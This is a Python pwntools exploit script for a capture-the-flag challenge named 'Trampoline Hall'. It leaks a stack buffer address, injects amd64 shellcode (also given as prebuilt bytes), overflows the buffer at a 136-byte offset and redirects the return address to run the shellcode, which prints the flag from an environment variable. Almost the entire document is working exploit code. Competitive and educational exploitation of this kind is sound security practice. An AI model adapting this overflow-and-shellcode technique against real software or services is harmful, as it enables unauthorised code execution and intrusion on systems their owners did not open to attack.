#!/usr/bin/env python3
"""
Trampoline Hall pwn — leak the stack buffer, drop shellcode on it, jump to it.
The shellcode reads the global `flag` pointer (getenv("FLAG"), stored at 0x409370
by main) and write()s the flag to stdout.

  python3 tramp_pwn.py                 # remote, SSL (default host/port below)
  python3 tramp_pwn.py ./trampoline    # test locally first (recommended)

Needs: pwntools
"""
import sys
from pwn import *

context.arch = "amd64"
context.log_level = "info"

HOST = "l-22b55cda34654717-8080.c3a73070.tb7.in"
PORT = 443
FLAG_PTR = 0x409370      # global that holds getenv("FLAG") result
OFFSET = 136             # buf(rbp-0x80)=128  + saved rbp(8) = return address

# shellcode: write(1, *FLAG_PTR, strlen(*FLAG_PTR)); exit(0)
try:
    sc = asm(f"""
        mov rsi, qword ptr [{FLAG_PTR}]
        xor rdx, rdx
    strlen:
        mov al, byte ptr [rsi+rdx]
        test al, al
        jz done
        inc rdx
        jmp strlen
    done:
        mov rax, 1
        mov rdi, 1
        syscall
        mov rax, 60
        xor rdi, rdi
        syscall
    """)
except Exception as e:
    log.warning(f"asm failed ({e}); using prebuilt bytes")
    sc = (b'H\x8b4%p\x93@\x00H1\xd2\x8a\x04\x16\x84\xc0t\x05H\xff\xc2\xeb\xf4'
          b'H\xc7\xc0\x01\x00\x00\x00H\xc7\xc7\x01\x00\x00\x00\x0f\x05'
          b'H\xc7\xc0<\x00\x00\x00H1\xff\x0f\x05')

assert len(sc) <= OFFSET, f"shellcode too long ({len(sc)} > {OFFSET})"


def start():
    if len(sys.argv) > 1 and sys.argv[1] not in ("remote",):
        return process(sys.argv[1])
    return remote(HOST, PORT, ssl=True)


io = start()

# menu -> option 1 (bounce)
io.recvuntil(b">")
io.sendline(b"1")

# bounce prints:  mat @ 0x7fff....
io.recvuntil(b"mat @ ")
leak = int(io.recvline().split()[0], 16)
log.success(f"buffer @ {leak:#x}")

# shellcode, pad to the return address, overwrite ret with buffer address
payload = sc.ljust(OFFSET, b"\x90") + p64(leak)
io.send(payload)

# the flag should come straight back on stdout
io.recvuntil(b"\n", timeout=2)          # consume the trailing puts() in bounce
data = io.recvall(timeout=3)
print(data.decode("latin-1", "replace"))

flag = re.search(rb"ctf7\{[^}]+\}", data)
if flag:
    log.success(flag.group().decode())
else:
    log.info("no flag in output — dropping to interactive")
    io.interactive()
